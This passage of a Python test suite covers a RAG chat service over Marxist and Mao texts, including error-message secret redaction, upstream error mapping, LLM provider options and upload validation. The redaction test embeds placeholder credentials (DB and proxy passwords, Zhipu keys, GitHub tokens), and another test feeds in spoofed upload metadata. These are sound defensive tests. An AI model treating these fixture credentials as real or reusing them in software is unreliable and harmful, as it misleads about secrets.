            admin_list = await ac.get("/ingest/jobs", headers=admin_headers)
            assert admin_list.status_code == 200
            assert any(j["job_id"] == job.job_id for j in admin_list.json())

            admin_cancel = await ac.post(
                f"/ingest/jobs/{job.job_id}/cancel", headers=admin_headers
            )
            assert admin_cancel.status_code == 200
            assert admin_cancel.json()["status"] == "cancelled"

            # Immediately clearing KB succeeds without hitting a stale 409 lock
            clear_resp = await ac.delete("/works?confirm=true", headers=admin_headers)
            assert clear_resp.status_code == 200
    finally:
        never_done.set()
        settings.admin_token = old_admin
        app.dependency_overrides.clear()
        await local_mgr.shutdown()


def test_tc14_extended_secret_redaction_and_db_error_sql_shielding():
    """Zhipu keys, GitHub PATs, socks5/postgres DSNs, SQL errors, JSONDecodeError & timeouts map safely."""
    from sqlalchemy.exc import OperationalError as SAOperationalError

    from classic_rag.api.app import map_provider_exception_to_http

    raw_err = (
        "Failed via socks5://proxy_u:proxy_p@10.0.0.2:1080 and "
        "postgresql+psycopg://db_u:db_super_pwd@pg.internal:5432/classic_rag | "
        "zhipu=a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4.SecretZhipuToken99 | "
        "gh=ghp_1234567890abcdefghijklmnopqrstuv | "
        "pat=github_pat_11ABCDEFG0123456789abcdef_XYZ"
    )
    scrubbed = sanitize_error_message(raw_err)
    for secret in (
        "proxy_p",
        "db_super_pwd",
        "SecretZhipuToken99",
        "ghp_1234567890abcdefghijklmnopqrstuv",
        "github_pat_11ABCDEFG0123456789abcdef_XYZ",
    ):
        assert secret not in scrubbed

    # SQLAlchemy DB exceptions must return 503 generic message without leaking SQL statements
    sa_exc = SAOperationalError(
        "SELECT id, embedding FROM chunks WHERE work_id = 42",
        {"work_id": 42},
        Exception("connection terminated"),
    )
    http_db = map_provider_exception_to_http(sa_exc)
    assert http_db.status_code == 503
    assert "SELECT id, embedding" not in str(http_db.detail)

    # Malformed upstream JSON (subclass of ValueError) must map to 502 Bad Gateway, NOT 400
    bad_json = json.JSONDecodeError("Expecting value", "<html>502 Bad Gateway</html>", 0)
    assert map_provider_exception_to_http(bad_json, default_upstream_status=400).status_code == 502

    # Upstream timeout on /models must map to 504 Gateway Timeout, NOT 400
    timeout_exc = httpx.ReadTimeout("timed out")
    assert map_provider_exception_to_http(timeout_exc, default_upstream_status=400).status_code == 504


@pytest.mark.asyncio
async def test_tc15_non_gemini_server_env_defaults_and_cold_start_meta_zero_network(caplog):
    """Server .env non-Gemini defaults work without BYOK headers, and cold-start Gemini /meta makes 0 API calls."""
    from classic_rag.api.app import get_provider_selection
    from classic_rag.llm.gemini_client import GeminiClient

    # 1. Cold-start GeminiClient without key returns 1,048,576 context window with zero warning logs
    caplog.clear()
    cold_gemini = GeminiClient(Settings(_env_file=None, gemini_api_key="", chat_model="gemini-2.5-flash"))
    lim = await cold_gemini.get_context_window_limit()
    assert lim == 1_048_576
    assert not any("Failed to query context window" in rec.message for rec in caplog.records)

    # 2. Server .env configured with Zhipu GLM works without X-API-* headers and never leaks key to OpenAI override
    old_vals = (
        settings.chat_provider,
        settings.chat_api_key,
        settings.chat_model,
    )
    settings.chat_provider = "zhipu"
    settings.chat_api_key = "1234567890abcdef1234567890abcdef.ServerZhipuKey12"
    settings.chat_model = "glm-4.5"
    try:
        sel_default = get_provider_selection(
            x_api_provider=None,
            x_api_key=None,
            x_api_base_url=None,
            x_embed_provider=None,
            x_embed_key=None,
            x_embed_base_url=None,
            x_embed_model=None,
        )
        assert sel_default.chat_provider == "zhipu"
        assert sel_default.chat_api_key.endswith("ServerZhipuKey12")

        sel_override = get_provider_selection(
            x_api_provider="openai",
            x_api_key=None,
            x_api_base_url=None,
            x_embed_provider=None,
            x_embed_key=None,
            x_embed_base_url=None,
            x_embed_model=None,
        )
        assert sel_override.chat_provider == "openai"
        assert sel_override.chat_api_key == ""

        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as ac:
            meta_resp = await ac.get("/meta")
            assert meta_resp.status_code == 200
            m = meta_resp.json()
            assert m["default_provider"] == "zhipu"
            assert m["has_server_key"] is True
            assert m["has_server_embed_key"] is True
            assert m["chat_model"] == "glm-4.5"
    finally:
        settings.chat_provider, settings.chat_api_key, settings.chat_model = old_vals


@pytest.mark.asyncio
async def test_tc16_thinking_off_gpt5_targeted_degradation_and_think_tag_stripping():
    """Verify thinking_level=NONE, gpt-5 preserving reasoning_effort+include_usage, and <think> stripping."""
    import anthropic
    import httpx2

    from classic_rag.llm.anthropic_client import AnthropicClient
    from classic_rag.llm.base import parse_rewrite_json
    from classic_rag.llm.gemini_client import build_thinking_config
    from classic_rag.rag.verifier import verify_citations

    # 1. Explicit NONE disables thinking on Gemini
    assert build_thinking_config(thinking_level="NONE", model_name="gemini-2.5-flash") is None
    assert build_thinking_config(thinking_level="", model_name="gemini-4-neon") is None

    # 2. gpt-5 omits temperature upfront and preserves BOTH reasoning_effort and stream_options in 1 call;
    #    thinking_level="NONE" omits reasoning_effort cleanly.
    seen_openai_bodies: list[dict] = []

    def _gpt5_handler(req: httpx.Request) -> httpx.Response:
        body = json.loads(req.content.decode("utf-8"))
        seen_openai_bodies.append(body)
        if "temperature" in body:
            return httpx.Response(
                400, json={"error": {"message": "Unsupported parameter: temperature"}}
            )
        sse = (
            'data: {"id":"c1","object":"chat.completion.chunk","created":1,"model":"gpt-5","choices":[{"index":0,"delta":{"content":"测试回复"},"finish_reason":"stop"}]}\n\n'
            'data: {"id":"c1","object":"chat.completion.chunk","created":1,"model":"gpt-5","choices":[],"usage":{"prompt_tokens":180,"completion_tokens":12,"total_tokens":192}}\n\n'
            "data: [DONE]\n\n"
        )
        return httpx.Response(200, text=sse, headers={"content-type": "text/event-stream"})

    async with httpx.AsyncClient(transport=httpx.MockTransport(_gpt5_handler)) as hc:
        oa = OpenAICompatClient(
            provider_id="openai",
            api_key="sk-test-gpt5-key",
            default_chat_model="gpt-5",
            http_client=hc,
        )
        evs = [
            ev
            async for ev in oa.stream_chat(
                "sys", [], "问题", model_override="gpt-5", thinking_level_override="HIGH"
            )
        ]
        assert len(seen_openai_bodies) == 1
        assert "temperature" not in seen_openai_bodies[0]
        assert seen_openai_bodies[0]["reasoning_effort"] == "high"
        assert seen_openai_bodies[0]["stream_options"] == {"include_usage": True}
        assert any(e.usage and e.usage.prompt_tokens == 180 for e in evs)

        seen_openai_bodies.clear()
        _ = [
            ev
            async for ev in oa.stream_chat(
                "sys", [], "问题", model_override="gpt-5", thinking_level_override="NONE"
            )
        ]
        assert "reasoning_effort" not in seen_openai_bodies[0]

    # 3. Anthropic with thinking_level="NONE" omits thinking block and uses max_tokens=8192
    seen_ant_bodies: list[dict] = []

    def _ant_handler(req: httpx2.Request) -> httpx2.Response:
        body = json.loads(req.content.decode("utf-8"))
        seen_ant_bodies.append(body)
        return httpx2.Response(
            200,
            json={
                "id": "m1",
                "type": "message",
                "role": "assistant",
                "model": body["model"],
                "content": [{"type": "text", "text": "回答正文"}],
                "stop_reason": "end_turn",
                "usage": {"input_tokens": 50, "output_tokens": 10},
            },
        )

    async with anthropic.DefaultAsyncHttpxClient(
        transport=httpx2.MockTransport(_ant_handler)
    ) as hc_ant:
        ant = AnthropicClient(api_key="sk-ant-key12345", http_client=hc_ant)
        ans = await ant.generate_answer(
            "sys", "user", model_override="claude-sonnet-4-20250514", thinking_level_override="NONE"
        )
        assert ans == "回答正文"
        assert "thinking" not in seen_ant_bodies[0]
        assert seen_ant_bodies[0]["max_tokens"] == 8192

    # 4. <think>...</think> blocks with braces or unverified draft quotes do not pollute rewrite JSON or citation verification
    noisy_rewrite = (
        '<think>先分析一下 {"draft": "bad json"} 用户问的是剩余价值</think>\n'
        '{"keywords": ["相对剩余价值"], "rewritten_query": "相对剩余价值生产", "inferred_authors": ["马克思"]}'
    )
    rw = parse_rewrite_json(noisy_rewrite, fallback_question="原问题")
    assert rw.keywords == ["相对剩余价值"]
    assert rw.rewritten_query == "相对剩余价值生产"

    chunk = RetrievedChunk(
        chunk_id=1,
        work_id=1,
        chunk_index=0,
        author="毛泽东",
        book_name="《毛泽东选集》",
        article_title="《实践论》",
        written_year=1937,
        category="哲学",
        source_tier="official",
        source_url=None,
        content="实践、认识、再实践、再认识，这种形式，循环往复以至无穷。",
        raw_content="实践、认识、再实践、再认识，这种形式，循环往复以至无穷。",
        vector_rank=1,
        lexical_rank=1,
        vector_distance=0.1,
        rrf_score=0.03,
    )
    ans_with_think = (
        "<think>草稿里排查网传假话“尊严只在剑锋之上，真理只在大炮射程之内”，不能引用。</think>"
        "正如原文指出：“实践、认识、再实践、再认识，这种形式，循环往复以至无穷。”"
    )
    chk = verify_citations(ans_with_think, [chunk])
    assert chk.passed is True


@pytest.mark.asyncio
async def test_tc17_stream_releases_db_tx_fallback_usage_empty_summary_guard_and_delete_mid_stream():
    """Verify 0 idle-in-tx during streaming, heuristic token fallback when usage omitted, empty summary guard, and delete-while-streaming safety."""
    from classic_rag.llm.base import ProviderUpstreamError

    mid_stream = asyncio.Event()
    resume_stream = asyncio.Event()

    class _NoUsageStreamLLM:
        provider_id = "ollama"
        embedding_signature = "ollama:bge-m3"
        recommended_max_vector_distance = 0.50

        def validate_credentials(self) -> None:
            return None

        async def get_context_window_limit(self, model_override=None) -> int:
            return 32_768

        async def count_chat_tokens(self, system_prompt, history, model_override=None) -> int:
            return 412

        async def compact_history(self, existing_summary, messages_to_compact, model_override=None) -> str:
            return "   "

        async def rewrite_query(self, question, history=None, model_override=None) -> RewriteResult:
            return RewriteResult(keywords=["矛盾"], rewritten_query=question)

        async def embed_texts(self, texts, task_type="RETRIEVAL_DOCUMENT", progress_cb=None):
            return [[0.01] * 1024 for _ in texts]

        async def embed_query(self, query: str) -> list[float]:
            return [0.01] * 1024

        async def stream_chat(self, *args, **kwargs):
            yield StreamEvent(text="无usage网关第一段，")
            mid_stream.set()
            await resume_stream.wait()
            yield StreamEvent(text="第二段完成。")

    class _StubRet:
        async def search(self, *args, **kwargs):
            return [
                RetrievedChunk(
                    chunk_id=1,
                    work_id=1,
                    chunk_index=0,
                    author="毛泽东",
                    book_name="《毛泽东选集》",
                    article_title="《矛盾论》",
                    written_year=1937,
                    category="哲学",
                    source_tier="official",
                    source_url=None,
                    content="测试原文",
                    raw_content="测试原文",
                    vector_rank=1,
                    lexical_rank=1,
                    vector_distance=0.18,
                    rrf_score=0.032,
                )
            ]

    rag = RagEngine(llm=_NoUsageStreamLLM(), retriever=_StubRet())  # type: ignore[arg-type]
    cid = f"cid_tx_{uuid.uuid4().hex[:8]}"
    conv_id: int | None = None
    conv2_id: int | None = None

    try:
        # 1. Stream releases DB transaction before LLM streaming and falls back to count_chat_tokens when usage is absent
        async with AsyncSessionLocal() as sess:
            conv = Conversation(title="新对话", client_id=cid)
            sess.add(conv)
            await sess.commit()
            await sess.refresh(conv)
            conv_id = conv.id

            gen = rag.chat_stream(sess, conv, "测试无 usage 流式回退与无事务持锁")
            evt_ctx = await anext(gen)
            evt_d1 = await anext(gen)
            assert evt_ctx["event"] == "context"
            assert evt_d1["event"] == "delta"
            # Crucial: pooled connection MUST NOT sit idle-in-transaction while streaming tokens!
            assert sess.in_transaction() is False

            resume_stream.set()
            rest = [e async for e in gen]
            done_evt = next(e for e in rest if e["event"] == "done")
            assert done_evt["data"]["usage"]["prompt_tokens"] == 412

            # Empty compact summary must raise ProviderUpstreamError and preserve existing summary/boundary
            conv_refreshed = await sess.get(Conversation, conv_id)
            assert conv_refreshed is not None
            conv_refreshed.summary = "已有的宝贵早期摘要"
            m_extra1 = Message(conversation_id=conv_id, role="user", content="追问2")
            m_extra2 = Message(conversation_id=conv_id, role="assistant", content="回答2")
            sess.add_all([m_extra1, m_extra2])
            await sess.commit()

            with pytest.raises(ProviderUpstreamError, match="摘要为空"):
                await rag.compact_conversation(sess, conv_refreshed, keep_recent_turns=1)
            await sess.rollback()

            verify_conv = await sess.get(Conversation, conv_id)
            assert verify_conv is not None
            assert verify_conv.summary == "已有的宝贵早期摘要"
            assert verify_conv.compacted_before_msg_id is None

        # 2. If conversation is deleted mid-stream, completion exits cleanly without StaleDataError
        mid_stream.clear()
        resume_stream.clear()
        async with AsyncSessionLocal() as sess2:
            conv2 = Conversation(title="将被中途删除", client_id=cid)
            sess2.add(conv2)
            await sess2.commit()
            await sess2.refresh(conv2)
            conv2_id = conv2.id

            gen2 = rag.chat_stream(sess2, conv2, "流式中途删除会话测试")
            await anext(gen2)  # context
            await anext(gen2)  # first delta

            async with AsyncSessionLocal() as del_sess:
                await del_sess.execute(delete(Conversation).where(Conversation.id == conv2_id))
                await del_sess.commit()

            resume_stream.set()
            tail_events = [e async for e in gen2]
            assert not any(e["event"] == "done" for e in tail_events)
            conv2_id = None
    finally:
        resume_stream.set()
        async with AsyncSessionLocal() as cleanup_sess:
            for target_id in (conv_id, conv2_id):
                if target_id is not None:
                    await cleanup_sess.execute(
                        delete(Conversation).where(Conversation.id == target_id)
                    )
            await cleanup_sess.commit()


@pytest.mark.asyncio
async def test_tc18_upload_locks_custom_tier_validates_bounds_before_embed_and_frontend_contracts():
    """Verify source_tier='custom' lock, pre-embed metadata/halfvec checks, symmetric catalog status, and UI contracts."""
    from classic_rag.ingest.catalog import get_catalog_with_status
    from classic_rag.llm.base import validate_embedding_vectors

    # 1. Uploaded Markdown with complete frontmatter (+ spoofed source_tier: official) MUST stay 'custom'
    spoof_md = """---
author: "马克思"
book_name: "测试选集"
article_title: "《伪造官方定本测试》"
written_year: 1848
source_tier: "official"
---

正文内容。
""".encode()
    parsed = parse_uploaded_text("spoof.md", spoof_md)
    assert parsed.source_tier == "custom"

    # 2. Boolean written_year, out-of-range written_year, and >256-char article_title fail immediately
    bool_year_md = b'---\nauthor: "A"\narticle_title: "B"\nwritten_year: true\n---\n\nbody'
    with pytest.raises(ValueError, match="布尔值"):
        parse_uploaded_text("bool_yr.md", bool_year_md)

    huge_year_md = b'---\nauthor: "A"\narticle_title: "B"\nwritten_year: 99999\n---\n\nbody'
    with pytest.raises(ValueError, match="超出允许范围"):
        parse_uploaded_text("huge_yr.md", huge_year_md)

    with pytest.raises(ValueError, match="超过上限 256 字符"):
        parse_uploaded_text("long.md", b"# short\n\nbody", article_title="《" + ("超长标题" * 70) + "》")

    # 3. halfvec float16 validation blocks NaN, Inf, and >65504 overflow
    with pytest.raises(ProviderBadRequestError, match="halfvec"):
        validate_embedding_vectors([[float("nan")] + [0.0] * 1023], 1024, "test:emb")
    with pytest.raises(ProviderBadRequestError, match="halfvec"):
        validate_embedding_vectors([[70_000.0] + [0.0] * 1023], 1024, "test:emb")

    # 4. Ingesting a core_10 Mao work marks the matching mao_anthology work as ingested=True too
    tag = uuid.uuid4().hex[:8]
    created_wid: int | None = None
    try:
        async with AsyncSessionLocal() as sess:
            w = Work(
                author="毛泽东",
                book_name="《毛泽东选集》第一卷",
                article_title="《矛盾论》",
                written_year=1937,
                category="哲学",
                language="zh",
                source_tier="official",
                source_url="https://www.marxists.org/chinese/maozedong/marxist.org-chinese-mao-193708.htm",
                embedding_model="gemini:gemini-embedding-001",
                content_hash=f"hash_sym_mao_{tag}",
            )
            sess.add(w)
            await sess.commit()
            await sess.refresh(w)
            created_wid = w.id

            _, items, _ = await get_catalog_with_status(sess, settings)
            mao_matches = [
                it
                for it in items
                if it.source_id == "mao_anthology" and it.article_title == "《矛盾论》"
            ]
            assert mao_matches and all(it.ingested is True and it.work_id == created_wid for it in mao_matches)
    finally:
        if created_wid is not None:
            async with AsyncSessionLocal() as sess:
                await sess.execute(delete(Work).where(Work.id == created_wid))
                await sess.commit()

    # 5. Merged Frontend audit contract checks on served index.html
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        ui = await ac.get("/")
        assert ui.status_code == 200
        for must_have in (
            "stripZeroWidth",
            "isVisibleAscii",
            "fetchKbWrite",
            "X-Admin-Token",
            "compactingConvId",
            "switchModalChatProviderDraft",
            "validateModalCandidate",
            "syncRightToggleBtnLabel",
        ):
            assert must_have in ui.text
